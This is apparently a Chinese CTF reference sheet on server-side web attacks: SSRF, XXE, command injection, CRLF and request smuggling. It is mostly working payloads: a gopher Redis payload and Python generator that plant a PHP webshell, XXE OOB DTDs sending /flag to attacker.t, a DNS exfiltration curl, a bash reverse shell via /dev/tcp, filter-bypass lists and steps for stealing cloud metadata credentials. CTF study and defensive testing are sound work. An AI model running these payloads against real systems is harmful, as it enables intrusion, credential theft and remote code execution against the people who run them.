---
title: "CTF Web - 服务端注入（SSRF/XXE/命令注入/请求走私）"
categories:
  - web
topics:
  - "SSRF"
  - "gopher"
  - "cloud metadata"
  - "XXE"
  - "command injection"
  - "CRLF injection"
  - "HTTP request smuggling"
signals:
  - "url="
  - "gopher://"
  - "file://"
  - "DOCTYPE"
  - "SYSTEM \"file"
  - "system("
  - "Transfer-Encoding"
  - "Content-Length"
load_when: "题目出现 URL 抓取/预览参数、XML 或 SOAP 解析、命令拼接、反代长连接异常时。"
---
# CTF Web — 服务端注入（SSRF/XXE/命令注入/请求走私）

> **适用版本**: HTTP/1.1 与 HTTP/2 反代, libxml2, PHP/Java/Python XML 解析器, Redis/MySQL/FastCGI, AWS IMDSv2
> **最后更新**: 2026-11-28
> **覆盖**: SSRF 协议与云元数据, gopher 打内网, XXE 带内/OOB/盲打, 命令注入绕过, CRLF 拆分, HTTP 请求走私
> **参考**: OWASP WSTG, OWASP Cheat Sheet, PortSwigger, AWS 文档, Gopherus

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [SSRF：协议与云元数据](#ssrf协议与云元数据)
  - [SSRF 打内网服务](#ssrf-打内网服务)
  - [XXE：基础与 OOB](#xxe基础与-oob)
  - [命令注入与绕过](#命令注入与绕过)
  - [CRLF 与响应拆分](#crlf-与响应拆分)
  - [HTTP 请求走私](#http-请求走私)
- [攻击链与解题流程](#攻击链与解题流程)
  - [Step 1：入口识别与协议探测](#step-1入口识别与协议探测)
  - [Step 2：SSRF 读云元数据](#step-2ssrf-读云元数据)
  - [Step 3：gopher 打内网](#step-3gopher-打内网)
  - [Step 4：XXE 取文件与 OOB](#step-4xxe-取文件与-oob)
  - [Step 5：命令注入拿 shell](#step-5命令注入拿-shell)
  - [Step 6：请求走私打前端](#step-6请求走私打前端)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

这四类漏洞的入口非常相似：都是「用户输入被服务端当作资源定位符或命令」使用。先定位参数语义，再决定攻击面。

| 入口特征 | 方向 |
|----------|------|
| `url=`、`image=`、`webhook=`、`feed=` | SSRF |
| 抓取结果会回显页面内容 | 带内 SSRF / XXE |
| 只显示「成功/失败」或延迟变化 | 盲 SSRF / 盲 XXE |
| 请求体是 XML、SOAP、SVG、DOCX 上传 | XXE |
| `ping`、`dns`、`convert`、`backup` 功能 | 命令注入 |
| `Location`、`next`、`lang`、`log` 参数 | CRLF |
| 前置 CDN/Nginx + 后置 Gunicorn/Tomcat | 请求走私 |

判断 SSRF 是否可回显：让目标访问自己的 HTTP 服务，看是否收到请求；用 `http://127.0.0.1:PORT` 扫端口，对比响应时间与错误信息。

---

## 核心知识点

### SSRF：协议与云元数据

URL 的 scheme 决定能做什么：

| Scheme | 能力 | 条件 |
|--------|------|------|
| `http(s)://` | 访问内网 HTTP 服务 | 校验最松 |
| `file://` | 读本地文件 | 允许任意 scheme |
| `gopher://` | 发任意 TCP 字节流 | 常用于打 Redis/MySQL/FastCGI |
| `dict://` | 单行命令，适合探测 | 老 curl |
| `ftp://` | 列目录/读文件 | |
| `ldap://` | 打 LDAP/JNDI | Java |
| `jar://` | 读 zip 内文件 | Java URLClassLoader |

`file://` 的变体：`file:///etc/passwd`、`file://localhost/etc/passwd`、`file:/etc/passwd`、`file:////etc/passwd`。

云元数据地址（只读这些端点是合法的信息收集）：

| 云 | URL | 额外要求 |
|----|-----|----------|
| AWS | `http://169.254.169.254/latest/meta-data/` | IMDSv2 需先 PUT 拿 token |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | 头 `Metadata-Flavor: Google` |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` | 头 `Metadata: true` |
| 阿里云 | `http://100.100.100.200/latest/meta-data/` | 无 |
| 腾讯云 | `http://metadata.tencentyun.com/latest/meta-data/` | 无 |

AWS IMDSv2 需要先 POST/PUT：

```http
PUT /latest/api/token HTTP/1.1
Host: 169.254.169.254
X-aws-ec2-metadata-token-ttl-seconds: 21600
```

拿到 token 后带 `X-aws-ec2-metadata-token` 头再读 `/latest/meta-data/iam/security-credentials/`。若只能发 GET，IMDSv2 下基本无解，转其他内网服务。

### SSRF 打内网服务

| 目标 | 端口 | 手法 |
|------|------|------|
| Redis | 6379 | gopher 写 cron/webshell/主从复制 |
| MySQL | 3306 | gopher 伪造握手（需已知密码 hash 或空密码） |
| FastCGI | 9000 | gopher 发 `SCRIPT_FILENAME` 执行 PHP |
| Docker API | 2375 | `http://127.0.0.1:2375/containers/json` 起容器挂载 `/` |
| Kubernetes | 10250 | kubelet exec API |
| etcd | 2379 | `v2/keys` 读配置 |
| Jenkins | 8080 | 未授权脚本控制台 |
| Elasticsearch | 9200 | `_search` 读数据 |

Redis 利用的关键是把命令按 RESP 协议编码进 gopher。一条完整 payload：

```
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a*3%0d%0a$3%0d%0aset%0d%0a$1%0d%0a1%0d%0a$34%0d%0a%0a%0a<?php system($_GET['c']);?>%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$3%0d%0adir%0d%0a$13%0d%0a/var/www/html%0d%0a*4%0d%0a$6%0d%0aconfig%0d%0a$3%0d%0aset%0d%0a$10%0d%0adbfilename%0d%0a$9%0d%0ashell.php%0d%0a*1%0d%0a$4%0d%0asave%0d%0a
```

要点：`%0d%0a` 是分隔符，长度前缀必须精确等于后面的字节数。手写容易错，优先用 Gopherus 生成：

```bash
python2 Gopherus.py --exploit redis
```

FastCGI 的 gopher payload 让 PHP-FPM 执行 `auto_prepend_file` 指定的文件，常与文件上传组合；`Gopherus --exploit fastcgi` 直接生成。

### XXE：基础与 OOB

带内 XXE 直接读文件：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><name>&xxe;</name></root>
```

无回显时走 OOB，外部 DTD 负责把内容拼进 URL：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/flag">
  <!ENTITY % dtd SYSTEM "http://attacker.t/evil.dtd">
  %dtd;
]>
<root><name>x</name></root>
```

`evil.dtd`：

```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.t/?x=%file;'>">
%all;
```

若报错信息会回显，用错误型外带（无需出网 HTTP）：

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///flag">
  <!ENTITY % eval "<!ENTITY &#x25; err SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %err;
]>
```

`expect://id` 在装了 expect 扩展时直接 RCE；`php://filter` 用于读 PHP 源码或规避编码问题。

XInclude 适合只能控制 XML 片段、不能改 DOCTYPE 的场景：

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</foo>
```

### 命令注入与绕过

注入点判定：先打无害的分隔符看是否新增输出或延迟。

| 分隔符 | 说明 |
|--------|------|
| `;` | 顺序执行 |
| `&&` | 前一条成功才执行 |
| `\|\|` | 前一条失败才执行 |
| `\|` | 管道，只看后一条输出 |
| `%0a` | 换行，绕过只查分号的过滤 |
| `` `cmd` `` / `$(cmd)` | 命令替换，可嵌在参数里 |
| `&` | 后台执行（Windows 同） |

盲注三件套：

```bash
ping -c 11 127.0.0.1          # 时间盲：11 个包约 10 秒
curl http://dnslog.t/$(whoami) # OOB：DNS 带外
id > /var/www/html/out.txt     # 写文件回读
```

绕过清单：

| 限制 | 绕过 |
|------|------|
| 空格被过滤 | `${IFS}`、`$IFS$9`、`%09`、`<`、`{cat,/flag}` |
| `cat` 被过滤 | `tac`、`nl`、`more`、`head`、`/bin/cat`、`c''at`、`c\at` |
| 斜杠被过滤 | `${PATH:0:1}`、`$PWD`、`echo BASE64 \| base64 -d` |
| 字母被过滤 | `$'\x63\x61\x74'`、`printf '\143\141\164'`、通配符 `/???/??t` |
| 关键字被过滤 | 变量拼接 `a=fl;b=ag;cat /$a$b` |
| 数字被过滤 | `$((~-1))` 等算术构造 |
| 反引号被过滤 | `$()` |

命令注入的伴生面：程序参数注入。`curl $url` 里传 `-o /var/www/html/x.php` 可写文件；`tar`、`git`、`ffmpeg` 的选项同样能被 `-` 开头的输入劫持。

### CRLF 与响应拆分

`\r\n` 出现在响应头或重定向里就能插入新头：

```http
GET /redirect?url=%0d%0aSet-Cookie:%20admin=1 HTTP/1.1
Host: t
```

常见效果：

- 注入 `Set-Cookie` 做会话固定。
- 注入两个 `\r\n` 造响应体，实现 XSS 或缓存投毒。
- 邮件/日志头注入（`Subject:` 换行加 `Bcc:`）。

绕过：`%0d%0a`、`%0a` 单换行、`%E5%98%8A%E5%98%8D`（Java/Tomcat 的 Unicode 变体）、双重编码 `%250d%250a`。

### HTTP 请求走私

走私成立的前提是前后端对「请求边界」理解不一致：

| 类型 | 前端 | 后端 | 结果 |
|------|------|------|------|
| CL.TE | 信 `Content-Length` | 信 `Transfer-Encoding` | 后端多读一个请求 |
| TE.CL | 信 `Transfer-Encoding` | 信 `Content-Length` | 前端只转发一部分 |
| TE.TE | 都支持 TE，但对混淆值处理不同 | 其中一个不识别 | 同 CL.TE |
| CL.0 | 前端按 CL | 后端忽略 body | 请求体变下一个请求 |

TE 混淆的写法（用于 TE.TE）：

```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked\r\nTransfer-Encoding: identity
Transfer-Encoding:\tchunked
```

CL.TE 的手工探测：

```http
POST / HTTP/1.1
Host: t
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

后端把 `0\r\n\r\n` 当结束，`SMUGGLED` 留在缓冲区，粘到下一个用户请求前面。若响应延迟 5 秒以上，说明后端在等更多数据，是 TE.CL 特征。

利用方向：绕过前端 `deny /admin` 限制（走私 `GET /admin`）、劫持下一个用户的请求（抓 Cookie）、缓存投毒。工具优先 Burp 的 HTTP Request Smuggler 扩展与 `smuggler.py`。

---

## 攻击链与解题流程

### Step 1：入口识别与协议探测

```bash
# 用自己控制的 HTTP 服务确认回连
python3 -m http.server 8000
curl "http://t/fetch?url=http://<your-ip>:8000/ping"

# 协议探测
for u in "file:///etc/passwd" "gopher://127.0.0.1:6379/_INFO" "dict://127.0.0.1:6379/info"; do
  echo "== $u"; curl -s --get "http://t/fetch" --data-urlencode "url=$u" | head -c 300
done
```

### Step 2：SSRF 读云元数据

```bash
curl -s --get "http://t/fetch" --data-urlencode "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
```

有回显就逐层读角色名，再读 `.../<role>` 拿临时凭据；无回显就看时间差或用 DNSLog。若返回 401/403，检查是不是 IMDSv2 要求 token。

### Step 3：gopher 打内网

```bash
# 生成 Redis 写 webshell 的 payload
python2 Gopherus.py --exploit redis

# 打 FastCGI
python2 Gopherus.py --exploit fastcgi
```

把生成的 `gopher://...` URL 编码后塞进参数。目标 Redis 若开了 `protected-mode` 且无密码，`CONFIG SET dir` 与 `CONFIG SET dbfilename` 可直接落文件；有密码时先 `AUTH`。

### Step 4：XXE 取文件与 OOB

```bash
# 起一个收 DTD 与回连的服务
python3 -m http.server 8000
# 上传/提交 XML，DTD 指向 http://<ip>:8000/evil.dtd
```

先用 `/etc/passwd` 验证解析，再用 `/flag` 或 `php://filter/convert.base64-encode/resource=/flag`。OOB 失败时检查：出网是否被禁、DTD 是否被解析、`%` 实体是否在外部 DTD 中（内部 DTD 的 `%` 有限制）。

### Step 5：命令注入拿 shell

```http
POST /ping HTTP/1.1
Host: t
Content-Type: application/x-www-form-urlencoded

host=127.0.0.1;id
```

确认回显后写 webshell 或反弹：

```bash
127.0.0.1;echo '<?php system($_GET[c]);?>' > /var/www/html/s.php
127.0.0.1;bash -c 'bash -i >& /dev/tcp/<ip>/4444 0>&1'
```

### Step 6：请求走私打前端

先确认 CL/TE 行为差异（时间差或差分响应），复用上节 CL.TE 模板，把 `SMUGGLED` 换成完整内层请求：

```http
5c
GPOST /admin HTTP/1.1
Host: t
Content-Length: 15

x=1
0
```

长度前缀必须与内层请求字节数一致，不同实现差异大，务必用工具反复校准。

---

## 常见变体与绕过

### SSRF 过滤绕过

| 过滤 | 绕过 |
|------|------|
| 屏蔽 `127.0.0.1` | `2130706433`、`017700000001`、`0x7f000001`、`127.1`、`[::1]`、`0.0.0.0` |
| 屏蔽 `localhost` | `127.0.0.1.nip.io`、`localtest.me`、DNS rebinding |
| 只允许 http | 302 跳转到 `gopher://`/`file://` |
| 检查后缀域名 | `evil.t` 放一个跳转到内网的 302 |
| 检查 `@` 前的域名 | `http://allowed.t@127.0.0.1/` |
| 禁止内网网段 | 十进制/八进制 IP、IPv6 映射 `::ffff:127.0.0.1` |
| 长度限制 | 短域名、`127.1` |

### XXE 过滤绕过

- 过滤 `<!DOCTYPE`：改用 XInclude、SVG、SOAP、DOCX 解析入口。
- 过滤 `SYSTEM`：大小写、实体拆分 `SY&#83;TEM`（部分解析器不认）。
- 只允许 UTF-8：用 UTF-16 编码整个 XML 绕过字符匹配。
- 禁止外部实体：尝试参数实体、`php://filter` 读本地、错误型带外。

---

## 工具与脚本模板

| 工具 | 用途 |
|------|------|
| Gopherus | 生成 Redis/MySQL/FastCGI gopher payload |
| SSRFmap | 自动化 SSRF 探测与利用 |
| interactsh / dnslog | 盲 SSRF/XXE 回连 |
| Burp Request Smuggler | 走私探测与利用 |
| smuggler.py | 命令行走私检测 |
| XXEinjector | XXE 自动化（OOB） |

### SSRF 端口扫描脚本

```python
import requests, time

T = "http://t/fetch"
for port in [22, 80, 443, 6379, 3306, 9000, 2375, 8080]:
    url = f"http://127.0.0.1:{port}/"
    t0 = time.time()
    try:
        r = requests.get(T, params={"url": url}, timeout=3)
        print(port, r.status_code, len(r.text), round(time.time() - t0, 2))
    except requests.Timeout:
        print(port, "timeout", round(time.time() - t0, 2))
```

### gopher Redis 模板

```python
import urllib.parse

def resp(*a):
    return b"*%d\r\n" % len(a) + b"".join(b"$%d\r\n%s\r\n" % (len(s), s) for s in (x.encode() for x in a))

p = resp("CONFIG", "SET", "dir", "/var/www/html") + resp("CONFIG", "SET", "dbfilename", "s.php")
p += resp("SET", "x", "<?php system($_GET['c']);?>") + resp("SAVE")
print("gopher://127.0.0.1:6379/_" + urllib.parse.quote(p, safe=""))
```

---

## 易错点与验证

| 现象 | 原因 | 处理 |
|------|------|------|
| SSRF 返回自己的页面 | 目标把 URL 当展示内容 | 看是否真发起请求，用 DNSLog 验证 |
| gopher 无响应 | 长度前缀错/`%0d%0a` 未编码 | 用生成器，别手拼 |
| Redis 写文件失败 | `dir` 无权限或 `protected-mode` | 换路径，先 `CONFIG GET dir` |
| XXE 解析报错 | DTD 语法或编码问题 | 先用最小 payload 验证实体生效 |
| OOB 收不到 | 出网被封/DTD 未取 | 换错误型外带或 file 协议 |
| 命令注入无回显 | 命令在非交互环境执行 | 用时间盲/OOB/写文件 |
| 走私探测超时 | 后端等待更多数据 | 缩短 body 或换 TE.CL 类型 |
| CRLF 无效 | 应用做了编码 | 双重编码、Unicode 变体 |

验证纪律：每类漏洞先拿「无害证据」（回连记录、`/etc/passwd`、`id` 输出），再升级到 RCE；保留原始请求与响应，区分「未触发」与「被过滤」。

---

## 进阶方向

- SSRF 与 Redis 主从复制：`SLAVEOF` 拉取恶意 RDB 落 module，比写 webshell 更稳。
- gopher 打 MySQL：伪造握手包需要处理 salt 与 auth 插件，常用现成脚本。
- XXE 与云元数据组合：SAML/XML 接口直接读 IMDS 凭据。
- HTTP/2 降级走私（H2.CL/H2.TE）：`Transfer-Encoding` 在 H2 中非法，但降级后注入。
- 请求走私与缓存投毒组合：污染 CDN 缓存打所有用户。

---

## 参考来源

- [OWASP WSTG — Server-Side Request Forgery](https://wstg.owasp.org/latest/11-Injection/18-Server-Side_Request_Forgery/) — 访问于 2026-11-28
- [OWASP WSTG — Command Injection](https://wstg.owasp.org/latest/11-Injection/11-Command_Injection/) — 访问于 2026-11-28
- [OWASP WSTG — XML Injection](https://wstg.owasp.org/latest/11-Injection/06-XML_Injection/) — 访问于 2026-11-28
- [OWASP WSTG — HTTP Request Smuggling](https://wstg.owasp.org/latest/11-Injection/15-HTTP_Request_Smuggling/) — 访问于 2026-11-28
- [OWASP WSTG — HTTP Response Splitting](https://wstg.owasp.org/latest/11-Injection/14-HTTP_Response_Splitting/) — 访问于 2026-11-28
- [OWASP Cheat Sheet — XML External Entity Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html) — 访问于 2026-11-28
- [PortSwigger — Server-side request forgery](https://portswigger.net/web-security/ssrf) — 访问于 2026-11-28
- [PortSwigger — XML external entity injection](https://portswigger.net/web-security/xxe) — 访问于 2026-11-28
- [PortSwigger — HTTP request smuggling](https://portswigger.net/web-security/request-smuggling) — 访问于 2026-11-28
- [AWS — Retrieve instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html) — 访问于 2026-11-28
- [Gopherus](https://github.com/tarunkant/Gopherus) — 访问于 2026-11-28
